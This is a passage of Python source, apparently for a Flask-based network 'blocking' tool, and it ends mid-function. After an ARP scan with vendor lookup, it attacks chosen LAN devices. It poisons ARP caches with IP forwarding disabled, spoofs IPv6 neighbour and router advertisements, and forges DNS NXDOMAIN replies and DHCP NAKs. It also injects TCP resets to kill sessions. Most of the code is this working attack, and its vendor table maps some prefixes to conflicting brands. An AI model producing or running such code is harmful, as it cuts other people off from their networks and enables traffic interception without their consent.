import os
import re
import sys
import time
import struct
import signal
import threading
import subprocess
import json
import socket
from flask import Flask, render_template, jsonify, request
from scapy.all import (
    ARP, Ether, srp, sendp, send, conf, IP, UDP, TCP, ICMP, Raw, sr1, sniff,
    IPv6, ICMPv6ND_NA, ICMPv6ND_RA, ICMPv6ND_NS, ICMPv6NDOptDstLLAddr,
    ICMPv6NDOptSrcLLAddr, ICMPv6DestUnreach, DNS, DNSQR, DNSRR, BOOTP, DHCP,
    get_if_hwaddr,
)
from scapy.layers.netbios import NBNSQueryRequest, NBNSNodeStatusResponse
from scapy.layers.dhcp import *
from flask_cors import CORS

app = Flask(__name__)
CORS(app)

# --- Configuration & Storage ---
DB_FILE = "devices.json"

def load_db():
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, 'r') as f:
                return json.load(f)
        except: pass
    return {"devices": {}}

def save_db(db):
    try:
        with open(DB_FILE, 'w') as f:
            json.dump(db, f, indent=4)
    except: pass

# --- Network Configuration Utilities ---

# Expanded OUI to Vendor mapping for brands popular in Pakistan & Global
VENDORS = {
    # Apple
    "00:03:93": "Apple", "00:05:02": "Apple", "00:0A:27": "Apple", "00:0A:95": "Apple",
    "00:11:24": "Apple", "00:14:51": "Apple", "00:16:CB": "Apple", "00:17:F2": "Apple",
    "00:19:E3": "Apple", "B0:D0:63": "Apple", "C0:E1:AC": "Apple", "D0:B3:3F": "Apple",
    # Samsung
    "00:00:F0": "Samsung", "00:07:AB": "Samsung", "00:0D:E5": "Samsung", "00:12:47": "Samsung",
    "00:15:99": "Samsung", "00:16:32": "Samsung", "00:16:DB": "Samsung", "00:17:B9": "Samsung",
    "00:17:C9": "Samsung", "00:18:AF": "Samsung", "00:1B:98": "Samsung", "F4:D4:88": "Samsung",
    # Xiaomi / Redmi
    "00:9E:C1": "Xiaomi", "00:EC:0A": "Xiaomi", "14:F6:5A": "Xiaomi", "18:59:36": "Xiaomi",
    "28:6C:07": "Xiaomi", "34:80:B3": "Xiaomi", "50:64:2B": "Xiaomi", "58:44:98": "Xiaomi",
    "64:09:80": "Xiaomi", "74:51:BA": "Xiaomi", "8C:BE:BE": "Xiaomi", "98:22:EF": "Xiaomi",
    "9C:99:A0": "Xiaomi", "A4:50:46": "Xiaomi", "AC:F7:F3": "Xiaomi", "C4:36:6C": "Xiaomi",
    # Vivo / iQOO
    "00:E5:EE": "Vivo", "04:D1:6E": "Vivo", "0C:71:0D": "Vivo", "28:5D:8E": "Vivo",
    "40:41:A5": "Vivo", "44:F4:59": "Vivo", "4C:F4:5B": "Vivo", "50:5F:F5": "Vivo",
    "5C:62:8B": "Vivo", "6C:F5:C6": "Vivo", "74:05:A5": "Vivo", "84:7B:57": "Vivo",
    "A8:BA:F3": "Vivo", "B0:73:45": "Vivo", "D0:22:BE": "Vivo", "F4:02:28": "Vivo",
    # Oppo / Realme / OnePlus
    "04:CB:88": "Oppo", "10:A8:29": "Oppo", "10:C6:1F": "Oppo", "14:3E:60": "Oppo",
    "1C:53:79": "Oppo", "24:CF:21": "Oppo", "34:E0:CF": "Oppo", "38:97:D1": "Oppo",
    "40:9C:28": "Oppo", "4C:D1:46": "Oppo", "50:8A:06": "Oppo", "58:85:E9": "Oppo",
    "60:21:C0": "Oppo", "64:2F:A0": "Oppo", "70:09:BE": "Oppo", "78:F7:BE": "Oppo",
    "80:EA:CA": "Oppo", "84:53:0C": "Oppo", "8C:E0:41": "Oppo", "94:65:2D": "Oppo",
    "98:02:8B": "Oppo", "A0:91:C8": "Oppo", "A4:D1:8C": "Oppo", "B0:D5:9D": "Oppo",
    "BC:D1:1F": "Oppo", "C0:38:96": "Oppo", "CC:63:F5": "Oppo", "E0:C3:D9": "Oppo",
    "F4:4E:FD": "Oppo", "F8:8C:21": "Oppo", "FC:58:FA": "Oppo",
    # Infinix / Tecno / Itel (Transsion)
    "00:08:22": "Infinix/Transsion", "00:18:AE": "Infinix/Transsion", "00:27:07": "Infinix/Transsion",
    "04:92:26": "Infinix/Transsion", "08:F0:4B": "Infinix/Transsion", "14:2D:21": "Infinix/Transsion",
    "1C:7B:21": "Infinix/Transsion", "24:C6:96": "Infinix/Transsion", "2C:F0:EE": "Infinix/Transsion",
    "30:CF:F0": "Infinix/Transsion", "48:57:02": "Infinix/Transsion", "50:C1:2B": "Infinix/Transsion",
    "68:D2:C2": "Infinix/Transsion", "74:96:B3": "Infinix/Transsion", "84:F0:46": "Infinix/Transsion",
    "9C:13:21": "Infinix/Transsion", "B4:62:93": "Infinix/Transsion", "C4:AB:12": "Infinix/Transsion",
    "D8:CB:8A": "Infinix/Transsion", "E4:8D:12": "Infinix/Transsion", "F0:65:DD": "Infinix/Transsion",
    # Huawei
    "00:18:82": "Huawei", "00:25:9E": "Huawei", "00:E0:FC": "Huawei", "04:F9:38": "Huawei",
    "08:19:A6": "Huawei", "0C:37:DC": "Huawei", "10:1B:54": "Huawei", "10:47:80": "Huawei",
    "10:C6:1F": "Huawei", "14:5B:D1": "Huawei", "18:DE:D7": "Huawei", "1C:1D:67": "Huawei",
    "20:08:ED": "Huawei", "20:2B:C1": "Huawei", "24:09:75": "Huawei", "24:1F:A0": "Huawei",
    # HP (Hewlett-Packard)
    "00:01:E6": "HP", "00:08:02": "HP", "00:0B:CD": "HP", "00:0E:7F": "HP",
    "00:11:0A": "HP", "00:13:21": "HP", "00:16:35": "HP", "00:17:08": "HP",
    "00:18:FE": "HP", "00:19:BB": "HP", "00:1A:4B": "HP", "00:1B:78": "HP",
    "00:1C:C4": "HP", "00:1E:0B": "HP", "00:1F:29": "HP", "00:21:5A": "HP",
    "00:22:64": "HP", "00:23:47": "HP", "00:24:81": "HP", "00:25:B3": "HP",
    "00:26:55": "HP", "04:09:73": "HP", "08:2E:5F": "HP", "0C:C4:7A": "HP",
    # Dell
    "00:06:5B": "Dell", "00:08:74": "Dell", "00:0B:DB": "Dell", "00:0D:56": "Dell",
    "00:0F:1F": "Dell", "00:11:43": "Dell", "00:12:3F": "Dell", "00:13:72": "Dell",
    "00:14:22": "Dell", "00:15:C5": "Dell", "00:16:76": "Dell", "00:18:8B": "Dell",
    "00:19:B9": "Dell", "00:1A:A0": "Dell", "00:1B:21": "Dell", "00:1C:23": "Dell",
    "00:1D:09": "Dell", "00:1E:4F": "Dell", "00:1F:29": "Dell", "00:21:70": "Dell",
    "00:22:19": "Dell", "00:23:AE": "Dell", "00:24:E8": "Dell", "00:25:64": "Dell",
    "00:26:B9": "Dell", "04:7D:7B": "Dell", "0C:D1:08": "Dell", "14:FE:B5": "Dell",
    # Lenovo
    "00:11:FD": "Lenovo", "00:12:FE": "Lenovo", "00:14:DF": "Lenovo", "00:15:58": "Lenovo",
    "00:19:40": "Lenovo", "00:1A:99": "Lenovo", "00:21:CC": "Lenovo", "04:7B:CB": "Lenovo",
    "08:3E:8E": "Lenovo", "0C:54:15": "Lenovo", "10:62:E5": "Lenovo", "20:76:8F": "Lenovo",
    # ASUS
    "00:0C:6E": "ASUSTek", "00:0E:A6": "ASUSTek", "00:11:2F": "ASUSTek", "00:13:D3": "ASUSTek",
    "00:15:F2": "ASUSTek", "00:17:31": "ASUSTek", "00:18:F3": "ASUSTek", "00:1A:92": "ASUSTek",
    "00:1B:FC": "ASUSTek", "00:1D:60": "ASUSTek", "00:1E:8C": "ASUSTek", "00:1F:C6": "ASUSTek",
    "00:22:15": "ASUSTek", "00:23:54": "ASUSTek", "00:24:8C": "ASUSTek", "00:26:18": "ASUSTek",
    "04:92:26": "ASUSTek", "08:60:6E": "ASUSTek", "0C:9D:92": "ASUSTek", "10:7B:44": "ASUSTek",
    # Acer
    "00:01:2E": "Acer", "00:04:20": "Acer", "00:0B:4D": "Acer", "00:1E:33": "Acer",
    "00:1F:16": "Acer", "00:23:7D": "Acer", "00:26:2D": "Acer", "10:14:4F": "Acer",
    # TP-Link
    "00:1D:0F": "TP-Link", "00:21:29": "TP-Link", "00:23:CD": "TP-Link", "00:25:86": "TP-Link",
    "00:27:19": "TP-Link", "14:CC:20": "TP-Link", "18:A6:F7": "TP-Link", "18:D6:C7": "TP-Link",
    "30:B5:C2": "TP-Link", "3C:46:D8": "TP-Link", "40:11:BF": "TP-Link", "40:11:BF": "TP-Link",
    # D-Link
    "00:05:5D": "D-Link", "00:0D:88": "D-Link", "00:0E:A6": "D-Link", "00:0F:3D": "D-Link",
    "00:11:95": "D-Link", "00:30:BD": "D-Link", "04:A1:51": "D-Link", "0C:5D:10": "D-Link",
    # Tenda
    "00:B0:0C": "Tenda", "04:95:E6": "Tenda", "08:40:F3": "Tenda", "50:2B:73": "Tenda",
    "C8:3A:35": "Tenda", "D4:6E:0E": "Tenda", "E8:65:D4": "Tenda", "F4:C3:52": "Tenda",
    # Mercusys
    "50:91:E3": "Mercusys", "60:99:A1": "Mercusys", "A0:8E:15": "Mercusys", "BC:3F:8F": "Mercusys",
    "D4:6E:5E": "Mercusys", "F4:5C:89": "Mercusys",
    # Specifics from user scan
    "EC:75:0C": "Tenda", "F4:6D:3F": "TP-Link", "90:78:B2": "Xiaomi", "60:FF:9E": "TP-Link",
}

class ArpManager:
    def __init__(self):
        self.dns_thread = None
        self.dhcp_thread = None
        self.sniff_thread = None
        self.ndp_thread = None
        self.reset_thread = None
        self.reset6_thread = None
        self.interface = conf.iface
        self.lock = threading.RLock()
        self.local_ip = self._detect_local_ip()
        self.real_mac = self._get_interface_mac()
        self.gateway_ip = self._detect_gateway()
        self.gateway_mac = self._get_mac(self.gateway_ip) if self.gateway_ip else None
        self._detect_subnet()
        self.gateway_ipv6 = self._detect_gateway_ipv6()
        self.local_ipv6_ll = self._get_local_ipv6_ll()
        self.active_targets = {}
        self.known_macs = {}
        self.bandwidth_stats = {}
        self.is_running = True
        self.global_state = False
        self.block_mode = "both"
        self.bw_lock = threading.Lock()
        self._reset_times = {}
        self.periodic_interval = None
        self.periodic_thread = None
        self.pulse_duration = None
        self.pulse_timer = None
        self._pulse_token = 0
        self._init_system()

    def _init_system(self):
        self._toggle_ip_forwarding(enable=False)
        self._start_sniffers()

    def _start_sniffers(self):
        sniffers = [
            ("sniff_thread", self._sniff_loop),
            ("dns_thread", self._dns_sniffer),
            ("dhcp_thread", self._dhcp_killer),
            ("ndp_thread", self._arp_responder),
            ("reset_thread", self._session_killer),
            ("reset6_thread", self._session_killer_v6),
        ]
        for attr, target in sniffers:
            if getattr(self, attr) is None:
                t = threading.Thread(target=target, daemon=True)
                t.start()
                setattr(self, attr, t)

    def _detect_local_ip(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.connect(('10.255.255.255', 1))
            return s.getsockname()[0]
        except Exception:
            return '127.0.0.1'
        finally:
            s.close()

    def _get_interface_mac(self):
        try:
            mac = get_if_hwaddr(self.interface)
            if mac and mac != "00:00:00:00:00:00":
                return mac
        except Exception:
            pass
        try:
            with open(f"/sys/class/net/{self.interface}/address") as f:
                return f.read().strip()
        except Exception:
            return "00:11:22:33:44:55"

    def _detect_gateway(self):
        try: return conf.route.route("0.0.0.0")[2]
        except Exception: return None

    @staticmethod
    def _ip_to_int(ip):
        return struct.unpack("!I", socket.inet_aton(ip))[0]

    def _detect_subnet(self):
        self.network_int = None
        self.netmask_int = None
        self.prefix = 24
        self._subnet_str = None

        try:
            with open("/proc/net/route") as f:
                for line in f.readlines()[1:]:
                    parts = line.split()
                    if len(parts) < 8 or parts[0] != self.interface:
                        continue
                    try:
                        dest = struct.pack("<I", int(parts[1], 16))
                        mask = struct.pack("<I", int(parts[7], 16))
                        dest_ip = socket.inet_ntoa(dest)
                        mask_ip = socket.inet_ntoa(mask)
                        mask = self._ip_to_int(mask_ip)
                    except Exception:
                        continue
                    if mask == 0:
                        continue
                    if (self._ip_to_int(self.local_ip) & self._ip_to_int(mask_ip)) != (self._ip_to_int(dest_ip) & self._ip_to_int(mask_ip)):
                        continue
                    prefix = sum(bin(int(x)).count("1") for x in mask_ip.split("."))
                    if prefix < 20:
                        continue
                    self.network_int = self._ip_to_int(dest_ip) & self._ip_to_int(mask_ip)
                    self.netmask_int = self._ip_to_int(mask_ip)
                    self.prefix = prefix
                    self._subnet_str = f"{socket.inet_ntoa(struct.pack('!I', self.network_int))}/{prefix}"
                    return
        except Exception:
            pass

        anchor = self.gateway_ip or self.local_ip
        if anchor and "." in anchor:
            base = ".".join(anchor.split(".")[:-1]) + ".0"
            self.network_int = self._ip_to_int(base)
            self.netmask_int = 0xFFFFFF00
            self.prefix = 24
            self._subnet_str = f"{base}/24"

    def _is_local_ip(self, ip):
        if not ip or self.network_int is None:
            return False
        try:
            val = self._ip_to_int(ip)
        except Exception:
            return False
        return (val & self.netmask_int) == (self.network_int & self.netmask_int)

    @staticmethod
    def _mode_allows(mode, family):
        return mode == "both" or mode == family

    def set_block_mode(self, mode):
        if mode not in ("ipv4", "ipv6", "both"):
            return False, "Invalid mode. Use ipv4, ipv6, or both."
        with self.lock:
            self.block_mode = mode
            targets = [(ip, info.get("mac")) for ip, info in self.active_targets.items()]
        for ip, mac in targets:
            if mac:
                self._ensure_attack(ip, mac, mode)
        return True, f"Blocking mode set to {mode}"

    def _target_mode(self, ip=None, mac=None):
        with self.lock:
            if ip:
                info = self.active_targets.get(ip)
                if info and info.get("running"):
                    return info.get("mode", self.block_mode)
            if mac:
                mac = mac.lower()
                for info in self.active_targets.values():
                    if info.get("running") and str(info.get("mac", "")).lower() == mac:
                        return info.get("mode", self.block_mode)
            if self.global_state:
                return self.block_mode
        return self.block_mode

    def _is_blocked_ip(self, ip, family="ipv4"):
        if not ip or ip in (self.gateway_ip, self.local_ip):
            return False
        if not self._is_local_ip(ip):
            return False
        with self.lock:
            if self.global_state:
                mode = self.block_mode
                blocked = True
            else:
                info = self.active_targets.get(ip)
                blocked = bool(info and info.get("running"))
                mode = info.get("mode", self.block_mode) if info else self.block_mode
        return blocked and self._mode_allows(mode, family)

    def _is_attacking_device(self, ip):
        if not ip or ip in (self.gateway_ip, self.local_ip):
            return False
        with self.lock:
            if self.global_state:
                return True
            info = self.active_targets.get(ip)
            return bool(info and info.get("running"))

    def _mac_is_tracked(self, mac):
        mac = (mac or "").lower()
        with self.lock:
            return any(
                str(info.get("mac", "")).lower() == mac and info.get("running")
                for info in self.active_targets.values()
            )

    def _is_blocked_mac(self, mac, family="ipv4"):
        if not mac:
            return False
        mac = mac.lower()
        if mac.startswith(("33:33", "ff:ff", "01:00:5e")):
            return False
        if mac in (self.real_mac.lower(), (self.gateway_mac or "").lower()):
            return False
        with self.lock:
            if self.global_state:
                mode = self.block_mode
                blocked = True
            else:
                matched = None
                for info in self.active_targets.values():
                    if info.get("running") and str(info.get("mac", "")).lower() == mac:
                        matched = info
                        break
                blocked = matched is not None
                mode = matched.get("mode", self.block_mode) if matched else self.block_mode
        return blocked and self._mode_allows(mode, family)

    def _get_target_mac(self, ip):
        with self.lock:
            info = self.active_targets.get(ip)
            if info and info.get("mac"):
                return info["mac"]
            return self.known_macs.get(ip)

    def _detect_gateway_ipv6(self):
        try:
            out = subprocess.run(
                ["ip", "-6", "route", "show", "default"],
                capture_output=True, text=True, timeout=2
            ).stdout
            for line in out.splitlines():
                m = re.search(r"via\s+(fe80::[0-9a-fA-F:]+)", line)
                if m:
                    return m.group(1)
        except Exception:
            pass
        try:
            out = subprocess.run(
                ["ip", "-6", "neigh", "show", "dev", str(self.interface)],
                capture_output=True, text=True, timeout=2
            ).stdout
            for line in out.splitlines():
                if "fe80::" not in line:
                    continue
                ll = line.split()[0]
                if (self.gateway_mac and self.gateway_mac.lower() in line.lower()) or "router" in line.lower():
                    return ll
        except Exception:
            pass
        try:
            if self.gateway_mac:
                b = [int(x, 16) for x in self.gateway_mac.split(":")]
                b[0] ^= 0x02
                return "fe80::%02x%02x:%02xff:fe%02x:%02x%02x" % (
                    b[0], b[1], b[2], b[3], b[4], b[5]
                )
        except Exception:
            pass
        return None

    def _get_local_ipv6_ll(self):
        try:
            out = subprocess.run(
                ["ip", "-6", "addr", "show", "dev", str(self.interface), "scope", "link"],
                capture_output=True, text=True, timeout=2
            ).stdout
            m = re.search(r"inet6\s+(fe80::[0-9a-fA-F:]+)/", out)
            if m:
                return m.group(1)
        except Exception:
            pass
        try:
            b = [int(x, 16) for x in self.real_mac.split(":")]
            b[0] ^= 0x02
            return "fe80::%02x%02x:%02xff:fe%02x:%02x%02x" % (
                b[0], b[1], b[2], b[3], b[4], b[5]
            )
        except Exception:
            return None

    def _toggle_ip_forwarding(self, enable=False):
        val = "1" if enable else "0"
        paths = [
            "/proc/sys/net/ipv4/ip_forward",
            "/proc/sys/net/ipv6/conf/all/forwarding",
            f"/proc/sys/net/ipv6/conf/{self.interface}/forwarding",
        ]
        for path in paths:
            try:
                with open(path, "w") as f:
                    f.write(val)
            except Exception:
                pass

    def _get_mac(self, ip):
        if not ip:
            return None
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=False)
            if ans:
                return ans[0][1].hwsrc
        except Exception:
            pass
        return None

    def _sniff_loop(self):
        """Sniff packets to calculate bandwidth per IP"""
        def packet_handler(pkt):
            try:
                if not pkt.haslayer(IP):
                    return
                src = pkt[IP].src
                dst = pkt[IP].dst
                if not (self._is_local_ip(src) or self._is_local_ip(dst)):
                    return
                size = len(pkt)
                now = time.time()
                with self.bw_lock:
                    for ip in (src, dst):
                        entry = self.bandwidth_stats.get(ip)
                        if entry is None:
                            entry = {"bytes": 0, "last_kbps": 0, "last_time": now}
                            self.bandwidth_stats[ip] = entry
                        entry["bytes"] += size
            except Exception:
                pass

        try:
            sniff(iface=self.interface, filter="ip", prn=packet_handler, store=0)
        except Exception:
            try:
                sniff(iface=self.interface, prn=packet_handler, store=0)
            except Exception:
                pass

    def get_bandwidth(self, ip):
        now = time.time()
        with self.bw_lock:
            stats = self.bandwidth_stats.get(ip)
            if not stats:
                return 0
            elapsed = now - stats["last_time"]
            if elapsed >= 1.0:
                kbps = (stats["bytes"] * 8) / (elapsed * 1024)
                stats["last_kbps"] = round(kbps, 2)
                stats["bytes"] = 0
                stats["last_time"] = now
            return stats["last_kbps"]

    def _detect_icon(self, vendor, name):
        name = name.lower()
        vendor = vendor.lower()
        if "apple" in vendor or "iphone" in name or "ipad" in name: return "mobile-alt"
        if "samsung" in vendor or "vivo" in vendor or "oppo" in vendor or "xiaomi" in vendor or "infinix" in vendor: return "mobile-alt"
        if "tv" in name or "smart" in name or "bravia" in name: return "tv"
        if "playstation" in name or "xbox" in name or "nintendo" in name: return "gamepad"
        if "desktop" in name or "pc" in name: return "desktop"
        if "laptop" in name or "hp" in vendor or "dell" in vendor or "lenovo" in vendor: return "laptop"
        return "laptop"

    def _get_hostname(self, ip):
        """Multi-protocol Hostname Discovery (DNS, NBNS, mDNS)"""
        # 1. Reverse DNS
        try: 
            return socket.gethostbyaddr(ip)[0].split('.')[0]
        except: pass

        # 2. NetBIOS (NBNS) - Good for Windows laptops/PCs
        try:
            pkt = IP(dst=ip)/UDP(sport=137, dport=137)/NBNSQueryRequest(QUESTION_NAME="*")
            ans = sr1(pkt, timeout=0.5, verbose=False)
            if ans and ans.haslayer(NBNSNodeStatusResponse):
                return ans.getlayer(NBNSNodeStatusResponse).RR_NAME.decode().strip()
        except: pass

        # 3. Handle default 'Unknown'
        return "Unknown Device"

    def scan(self):
        if not self.gateway_ip:
            return []
        ip_range = self._subnet_str or (".".join(self.gateway_ip.split(".")[:-1]) + ".0/24")

        try:
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_range),
                timeout=2, retry=1, verbose=False, iface=self.interface
            )
        except Exception:
            ans = []

        db = load_db().get("devices", {})
        devices = []
        seen = set()
        for _, rec in ans:
            ip = rec.psrc
            mac = rec.hwsrc
            if ip == self.gateway_ip or ip in seen:
                continue
            seen.add(ip)
            with self.lock:
                self.known_macs[ip] = mac

            # Lookup Vendor
            oui = mac.upper()[:8]
            vendor = VENDORS.get(oui, "Unknown Vendor")

            # If still unknown, check for Randomized MAC pattern
            if vendor == "Unknown Vendor" and oui[1] in '26AE':
                vendor = "Randomized (Private) MAC"
            elif vendor == "Unknown Vendor":
                for prefix, name in VENDORS.items():
                    if oui.startswith(prefix):
                        vendor = name
                        break
            
            # Persistent Data
            saved_info = db.get(mac, {})
            name = saved_info.get("name") or self._get_hostname(ip)
            icon = saved_info.get("icon") or self._detect_icon(vendor, name)
            
            is_attacking = self._is_attacking_device(ip)
            with self.lock:
                info = self.active_targets.get(ip)
                dev_mode = info.get("mode", self.block_mode) if info else self.block_mode

            devices.append({
                "ip": ip, "mac": mac, "vendor": vendor,
                "name": name, "icon": icon,
                "attacking": is_attacking,
                "mode": dev_mode,
                "bandwidth": self.get_bandwidth(ip)
            })
        return devices

    def _spoof_loop(self, ip, mac, mode="both"):
        self._toggle_ip_forwarding(enable=False)
        real_mac = self.real_mac
        use_v4 = self._mode_allows(mode, "ipv4")
        use_v6 = self._mode_allows(mode, "ipv6")

        v4_packets = []
        if use_v4:
            v4_packets = [
                Ether(dst=mac, src=real_mac)/ARP(
                    op=2, pdst=ip, hwdst=mac, psrc=self.gateway_ip, hwsrc=real_mac
                ),
                Ether(dst=self.gateway_mac, src=real_mac)/ARP(
                    op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=ip, hwsrc=real_mac
                ),
            ]

        v6_packets = []
        if use_v6:
            if self.gateway_ipv6:
                v6_packets.append(
                    Ether(dst=mac, src=real_mac)/IPv6(src=self.gateway_ipv6, dst="ff02::1")/
                    ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=1, O=1)/
                    ICMPv6NDOptDstLLAddr(lladdr=real_mac)
                )
                v6_packets.append(
                    Ether(dst=mac, src=real_mac)/IPv6(src=self.gateway_ipv6, dst="ff02::1")/
                    ICMPv6ND_RA(chlim=255, M=0, O=0, routerlifetime=0, prf='High')/
                    ICMPv6NDOptSrcLLAddr(lladdr=real_mac)
                )
            if self.local_ipv6_ll:
                v6_packets.append(
                    Ether(dst=mac, src=real_mac)/IPv6(src=self.local_ipv6_ll, dst="ff02::1")/
                    ICMPv6ND_RA(chlim=255, M=0, O=0, routerlifetime=1800, prf='High')/
                    ICMPv6NDOptSrcLLAddr(lladdr=real_mac)
                )

        iteration = 0
        peers = []
        while True:
            with self.lock:
                info = self.active_targets.get(ip)
                if not info or not info.get("running"):
                    break
                if str(info.get("mac", "")).lower() != mac.lower():
                    break
                if info.get("mode", "both") != mode:
                    break
                if use_v4 and iteration % 5 == 0:
                    peers = [
                        (pip, pmac) for pip, pmac in self.known_macs.items()
                        if pip not in (ip, self.gateway_ip, self.local_ip)
                        and pmac and pmac.lower() != mac.lower()
                    ]
            iteration += 1
            try:
                if use_v4:
                    for pkt in v4_packets:
                        sendp(pkt, count=2, inter=0.005, verbose=False)
                if use_v6:
                    for pkt in v6_packets:
                        sendp(pkt, verbose=False)
                if use_v4 and iteration % 5 == 1:
                    for pip, pmac in peers:
                        try:
                            sendp(Ether(dst=mac, src=real_mac)/ARP(
                                op=2, pdst=ip, hwdst=mac, psrc=pip, hwsrc=real_mac
                            ), verbose=False)
                            sendp(Ether(dst=pmac, src=real_mac)/ARP(
                                op=2, pdst=pip, hwdst=pmac, psrc=ip, hwsrc=real_mac
                            ), verbose=False)
                        except Exception:
                            pass
                time.sleep(0.3)
            except Exception:
                time.sleep(0.1)

    def _dns_sniffer(self):
        """Return NXDOMAIN for DNS queries from blocked devices."""
        def process_dns(pkt):
            try:
                if not pkt.haslayer(DNS) or not pkt.haslayer(IP) or pkt[DNS].qr != 0:
                    return
                target_ip = pkt[IP].src
                if not self._is_blocked_ip(target_ip):
                    return
                target_mac = self._get_target_mac(target_ip) or pkt[Ether].src
                resp = Ether(dst=target_mac, src=self.real_mac)/\
                       IP(src=pkt[IP].dst, dst=target_ip)/\
                       UDP(dport=pkt[UDP].sport, sport=53)/\
                       DNS(id=pkt[DNS].id, qr=1, aa=1, rcode=3, qd=pkt[DNS].qd)
                sendp(resp, count=2, verbose=False)
            except Exception:
                pass

        try:
            sniff(filter="udp port 53", prn=process_dns, store=0, iface=self.interface)
        except Exception:
            pass

    def _dhcp_killer(self):
        """Blocks blocked devices from obtaining IP addresses via DHCP NAK."""
        def process_dhcp(pkt):
            try:
                if not pkt.haslayer(DHCP) or not pkt.haslayer(BOOTP):
                    return
                msg_type = None
                for opt in pkt[DHCP].options:
                    if isinstance(opt, tuple) and len(opt) >= 2 and opt[0] == "message-type":
                        msg_type = opt[1]
                        break
                if msg_type not in [1, 3]:
                    return
                target_mac = pkt[Ether].src
                if not self._is_blocked_mac(target_mac):
                    return
                nak = Ether(dst=target_mac, src=self.real_mac)/\
                      IP(src=self.gateway_ip, dst="255.255.255.255")/\
                      UDP(sport=67, dport=68)/\
                      BOOTP(op=2, xid=pkt[BOOTP].xid, yiaddr="0.0.0.0",
                            siaddr="0.0.0.0", chaddr=pkt[BOOTP].chaddr)/\
                      DHCP(options=[("message-type", "nak"),
                                    ("server_id", self.gateway_ip), "end"])
                sendp(nak, count=2, verbose=False)
            except Exception:
                pass

        try:
            sniff(filter="udp port 67 or 68", prn=process_dhcp, store=0, iface=self.interface)
        except Exception:
            pass

    def _arp_responder(self):
        """Answer ARP/NDP requests for blocked devices to keep poisoning persistent."""
        def handle(pkt):
            try:
                if pkt.haslayer(ARP):
                    arp = pkt[ARP]
                    if arp.op != 1:
                        return
                    requester_ip = arp.psrc
                    requester_mac = pkt[Ether].src if pkt.haslayer(Ether) else arp.hwsrc
                    if arp.pdst == self.gateway_ip and self._is_blocked_ip(requester_ip):
                        reply = Ether(dst=requester_mac, src=self.real_mac)/ARP(
                            op=2, psrc=self.gateway_ip, hwsrc=self.real_mac,
                            pdst=requester_ip, hwdst=requester_mac
                        )
                        sendp(reply, verbose=False)
                    elif self._is_blocked_ip(arp.pdst):
                        reply = Ether(dst=requester_mac, src=self.real_mac)/ARP(
                            op=2, psrc=arp.pdst, hwsrc=self.real_mac,
                            pdst=requester_ip, hwdst=requester_mac
                        )
                        sendp(reply, verbose=False)
                elif pkt.haslayer(ICMPv6ND_NS) and pkt.haslayer(IPv6) and self.gateway_ipv6:
                    ns = pkt[ICMPv6ND_NS]
                    requester_mac = pkt[Ether].src
                    if ns.tgt == self.gateway_ipv6 and self._is_blocked_mac(requester_mac):
                        na = Ether(dst=requester_mac, src=self.real_mac)/\
                             IPv6(src=self.gateway_ipv6, dst=pkt[IPv6].src)/\
                             ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=1, O=1)/\
                             ICMPv6NDOptDstLLAddr(lladdr=self.real_mac)
                        sendp(na, verbose=False)
            except Exception:
                pass

        try:
            sniff(filter="arp or icmp6", prn=handle, store=0, iface=self.interface)
        except Exception:
            try:
                sniff(filter="arp", prn=handle, store=0, iface=self.interface)
            except Exception:
                pass

    def _should_send_reset(self, key, interval=0.5):
        now = time.time()
        with self.lock:
            last = self._reset_times.get(key, 0)
            if now - last < interval:
                return False
            self._reset_times[key] = now
            if len(self._reset_times) > 4096:
                cutoff = now - 10
                self._reset_times = {k: v for k, v in self._reset_times.items() if v > cutoff}
        return True

    def _session_killer(self):
        """Tear down active TCP/UDP sessions of blocked devices with RST/ICMP."""
        def handle(pkt):
            try:
                if not pkt.haslayer(IP) or not pkt.haslayer(Ether):
                    return
                src = pkt[IP].src
                dst = pkt[IP].dst
                target_ip = None
                if self._is_blocked_ip(src):
                    target_ip = src
                elif self._is_blocked_ip(dst):
                    target_ip = dst
                if not target_ip or self.local_ip in (src, dst):
                    return
                mac = self._get_target_mac(target_ip)
                if not mac:
                    return

                if pkt.haslayer(TCP):
                    t = pkt[TCP]
                    flags = int(t.flags)
                    if flags & 0x04:
                        return
                    if not self._should_send_reset((target_ip, src, dst, t.sport, t.dport), 0.5):
                        return
                    if src == target_ip:
                        if flags & 0x02:
                            rst = Ether(dst=mac, src=self.real_mac)/\
                                  IP(src=dst, dst=target_ip)/\
                                  TCP(sport=t.dport, dport=t.sport, flags="RA",
                                      seq=0, ack=t.seq + 1)
                        else:
                            seq = t.ack if (flags & 0x10) else 0
                            rst = Ether(dst=mac, src=self.real_mac)/\
                                  IP(src=dst, dst=target_ip)/\
                                  TCP(sport=t.dport, dport=t.sport, flags="R", seq=seq)
                        sendp(rst, verbose=False)
                        if dst != self.gateway_ip:
                            out_mac = self._get_target_mac(dst) or self.gateway_mac
                            if out_mac:
                                hdr_len = (t.dataofs * 4) if t.dataofs else 20
                                payload_len = len(bytes(t.payload))
                                if flags & 0x02:
                                    rst2 = Ether(dst=out_mac, src=self.real_mac)/\
                                           IP(src=target_ip, dst=dst)/\
                                           TCP(sport=t.sport, dport=t.dport, flags="RA",
                                               seq=0, ack=t.seq + 1)
                                else:
                                    rst2 = Ether(dst=out_mac, src=self.real_mac)/\
                                           IP(src=target_ip, dst=dst)/\
                                           TCP(sport=t.sport, dport=t.dport, flags="R",
                                               seq=t.seq + hdr_len + payload_len)
                                sendp(rst2, verbose=False)
                    else:
                        flags = int(t.flags)
                        if flags & 0x02:
                            seq = t.seq + 1
                        else:
                            seq = t.seq + ((t.dataofs * 4) if t.dataofs else 20) + len(bytes(t.payload))
                        rst = Ether(dst=mac, src=self.real_mac)/\
                              IP(src=src, dst=target_ip)/\
                              TCP(sport=t.sport, dport=t.dport, flags="R", seq=seq)
                        sendp(rst, verbose=False)
                elif pkt.haslayer(UDP):
                    if src != target_ip:
                        return
                    u = pkt[UDP]
                    if (u.dport == 53 or u.sport == 53 or
                            u.dport in (67, 68) or u.sport in (67, 68)):
                        return
                    if not self._should_send_reset((target_ip, src, dst, u.sport, u.dport), 0.3):
                        return
                    quote = bytes(pkt[IP])[:28]
